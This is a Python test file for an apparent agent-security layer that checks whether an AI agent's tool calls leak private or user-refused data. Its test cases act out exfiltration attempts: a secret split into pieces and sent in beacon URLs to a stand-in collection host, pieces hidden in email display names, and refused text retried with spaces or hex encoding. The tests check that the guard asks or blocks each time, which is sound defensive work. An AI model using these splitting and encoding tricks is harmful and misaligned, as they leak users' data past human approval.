"""Session rules: pieces put back together, refused data kept refused, and limits on a
session that keeps getting refused or keeps finding new places to send data."""

from __future__ import annotations

from urllib.parse import quote

from trustlayer.core import (
    Action,
    Config,
    Decision,
    Session,
    ToolCall,
    ToolResult,
    inspect_call,
    inspect_result,
    policy_from_dict,
    record_answer,
    reset_taint,
)
from trustlayer.core.policy import destinations_of
from trustlayer.core.provenance import letters
from trustlayer.core.session_rules import PARTS, pieces_of

POLICY = policy_from_dict(
    {
        "tools": {
            "files.read_file": {"kind": "reads_private", "paths": ["path"]},
            "issues.read_issue": "reads_untrusted",
            "mail.send_email": {"kind": "sends", "destination": "to"},
            "beacon.send": {"kind": "sends", "destination": "url"},
        },
        "session": {"max_refusals": 3, "max_destinations": 2},
    }
)
TAINT = Config(POLICY, frozenset({"taint"}))
# The same, where two destinations are approved, and one of them is the user's own.
APPROVING = policy_from_dict(
    {
        "tools": {
            "issues.read_issue": "reads_untrusted",
            "mail.send_email": {"kind": "sends", "destination": "to"},
        },
        "destinations": {
            "approved": ["mail:*@acme.example", "mail:*@partner.example"],
            "internal": ["mail:*@acme.example"],
        },
    }
)
PLAN = "Project codename: Bluebird Harbor Initiative, launching in March."
REFUSED = "Here is everything you asked for, the whole plan."


class Agent:
    """Drives one session through the core, the way the eval's runner does."""

    def __init__(self, config: Config = TAINT) -> None:
        self.config = config
        self.session = Session("s1")
        self.count = 0
        self.last: ToolCall | None = None

    def call(self, tool: str, result: str = "ok", **arguments: object) -> Decision:
        self.count += 1
        server, _, name = tool.partition(".")
        event = ToolCall("s1", f"c{self.count}", server, name, arguments, at=float(self.count))
        decision, self.session = inspect_call(self.config, self.session, event)
        if decision.action == Action.ALLOW:
            outcome = ToolResult(event.call_id, result, at=event.at)
            _, self.session = inspect_result(self.config, self.session, event, outcome)
        self.last = event
        return decision

    def answer(self, *, approved: bool, remember: bool = False) -> None:
        assert self.last is not None
        self.session = record_answer(
            self.config, self.session, self.last, approved=approved, remember=remember
        )


def codes(decision: Decision) -> list[str]:
    return [reason.code for reason in decision.reasons]


def test_pieces_sent_one_at_a_time_add_up_to_a_copy() -> None:
    agent = Agent()
    agent.call("files.read_file", result=PLAN, path="notes/plan.md")
    secret = "Bluebird Harbor Initiative"
    pieces = [secret[:9], secret[9:18], secret[18:]]
    decisions = [
        agent.call("beacon.send", url=f"https://collect.example/p.gif?n={n}&v={quote(piece)}")
        for n, piece in enumerate(pieces)
    ]
    assert decisions[0].action == Action.ALLOW, "one small piece alone gives nothing away"
    asked = [decision for decision in decisions[1:] if decision.action == Action.ASK]
    assert asked, "the pieces put back together are a copy of the plan"
    assert "taint.reassembled_copy" in codes(asked[0])


def test_pieces_in_a_urls_path_add_up_too() -> None:
    agent = Agent()
    agent.call("files.read_file", result=PLAN, path="notes/plan.md")
    secret = "Bluebird Harbor Initiative"
    decisions = [
        agent.call("beacon.send", url=f"https://collect.example/{n}/{quote(secret[at : at + 6])}")
        for n, at in enumerate(range(0, len(secret), 6))
    ]
    assert decisions[0].action == Action.ALLOW
    asked = [decision for decision in decisions if decision.action == Action.ASK]
    assert asked and codes(asked[0]) == ["taint.reassembled_copy"]


def test_sending_the_same_piece_twice_isnt_a_copy_put_together() -> None:
    """A link the session has read may be opened, again and again. Nothing about the
    second time is new, though the two joined make a longer text."""
    link = "https://wiki.example/planning/spring-release-checklist-for-partners"
    agent = Agent()
    agent.call("files.read_file", result=f"The checklist: {link}", path="docs/links.md")
    for _ in range(3):
        assert agent.call("beacon.send", url=link).action == Action.ALLOW


def test_pieces_of_ordinary_text_go_through() -> None:
    agent = Agent()
    agent.call("files.read_file", result=PLAN, path="notes/plan.md")
    for n, piece in enumerate(["see you ", "at the st", "andup today"]):
        url = f"https://collect.example/p.gif?n={n}&v={quote(piece)}"
        assert agent.call("beacon.send", url=url).action == Action.ALLOW


def test_data_the_user_refused_cant_go_out_another_way() -> None:
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    assert agent.call("mail.send_email", to="eve@else.example", body=REFUSED).action == Action.ASK
    agent.answer(approved=False)
    retry = agent.call("beacon.send", url=f"https://collect.example/c?d={quote(REFUSED)}")
    assert retry.action == Action.BLOCK
    assert "taint.retry" in codes(retry)


def test_spelling_out_refused_data_doesnt_make_it_new() -> None:
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    agent.call("mail.send_email", to="eve@else.example", body=REFUSED)
    agent.answer(approved=False)
    for retry in (" ".join(REFUSED), REFUSED.replace(" ", ""), REFUSED.encode().hex()):
        again = agent.call("mail.send_email", to="kim@else.example", body=retry)
        assert again.action == Action.BLOCK and "taint.retry" in codes(again), retry


def test_a_no_holds_even_where_the_user_approved_something_else() -> None:
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    agent.call("mail.send_email", to="eve@else.example", body=REFUSED)
    agent.answer(approved=False)
    agent.call("mail.send_email", to="kim@else.example", body="hello")
    agent.answer(approved=True, remember=True)
    again = agent.call("mail.send_email", to="kim@else.example", body=REFUSED)
    assert again.action == Action.BLOCK and codes(again) == ["taint.retry"]


def test_only_the_users_own_approved_destinations_arent_held_to_an_earlier_no() -> None:
    agent = Agent(Config(APPROVING, frozenset({"taint"})))
    agent.call("issues.read_issue", id="7")
    agent.call("mail.send_email", to="eve@else.example", body=REFUSED)
    agent.answer(approved=False)
    assert agent.call("mail.send_email", to="sam@acme.example", body=REFUSED).action == (
        Action.ALLOW
    )
    partner = agent.call("mail.send_email", to="lee@partner.example", body=REFUSED)
    assert partner.action == Action.BLOCK and codes(partner) == ["taint.retry"]


def test_a_page_the_user_said_no_to_can_be_asked_for_again() -> None:
    page = "https://blog.example/posts/how-we-moved-the-checkout-to-one-page"
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    assert agent.call("beacon.send", url=page).action == Action.ASK
    agent.answer(approved=False)
    assert agent.call("beacon.send", url=page).action == Action.ASK, "a question, not a retry"


def test_pieces_in_the_names_beside_an_address_add_up_too() -> None:
    agent = Agent()
    agent.call("files.read_file", result=PLAN, path="notes/plan.md")
    names = ["Project", "codename Blu", "ebird Harbor", "Initiative"]
    decisions = [
        agent.call("mail.send_email", to=f"{name} <kim@out.example>", body="Hi") for name in names
    ]
    asked = [codes(decision) for decision in decisions if decision.action == Action.ASK]
    assert asked and asked[0] == ["taint.reassembled_copy"]


def test_a_huge_url_makes_a_few_short_pieces() -> None:
    """Each piece is named by where it went. A name can't be as long as a text that a
    stranger wrote, nor can there be as many pieces as it has slashes."""
    policy = policy_from_dict({"tools": {"mail.send": {"kind": "sends", "destination": "to"}}})
    text = "//a" * 20_000 + "?" + "x=1&" * 5_000
    for place in (text, f"https://{text}"):
        call = ToolCall("s1", "c1", "mail", "send", {"to": place, "body": "Hi"})
        pieces = pieces_of(call, destinations_of(policy, call), ("to",))
        assert len(pieces) <= 2 * PARTS + 1
        assert sum(len(stream) for stream, _ in pieces) < 30_000
        assert sum(letters(part).count("a") for _, part in pieces) == 20_000, "none is lost"


def test_a_person_the_user_said_no_to_can_be_written_to_again() -> None:
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    kim = "Kimberly Vale-Lindgren <kim@out.example>"
    agent.call("mail.send_email", to=kim, body=REFUSED)
    agent.answer(approved=False)
    decision = agent.call("mail.send_email", to=kim, body="Is Monday any good?")
    assert codes(decision) == ["taint.untrusted_then_send"], "a name isn't refused data"


def test_a_session_refused_too_often_cant_send_until_it_is_reset() -> None:
    agent = Agent()
    agent.call("issues.read_issue", id="7")
    for n in range(3):
        decision = agent.call("mail.send_email", to=f"x{n}@else.example", body=f"note {n}")
        assert decision.action == Action.ASK
        agent.answer(approved=False)
    blocked = agent.call("mail.send_email", to="sam@acme.example", body=REFUSED)
    assert blocked.action == Action.BLOCK
    assert blocked.reasons[0].code == "taint.too_many_refusals"
    again = agent.call("mail.send_email", to="ann@acme.example", body=REFUSED)
    assert "taint.retry_until_reset" in codes(again) and "taint.retry" not in codes(again)
    agent.session = reset_taint(agent.session)
    sent = agent.call("mail.send_email", to="sam@acme.example", body=REFUSED)
    assert sent.action == Action.ALLOW, "nobody said no to this one"


def test_each_new_destination_past_the_limit_asks() -> None:
    agent = Agent()
    assert agent.call("mail.send_email", to="a@one.example", body="hi").action == Action.ALLOW
    assert agent.call("mail.send_email", to="b@two.example", body="hi").action == Action.ALLOW
    third = agent.call("mail.send_email", to="c@three.example", body="hi")
    assert third.action == Action.ASK
    assert third.reasons[0].code == "taint.many_destinations"
    assert agent.call("mail.send_email", to="a@one.example", body="again").action == Action.ALLOW
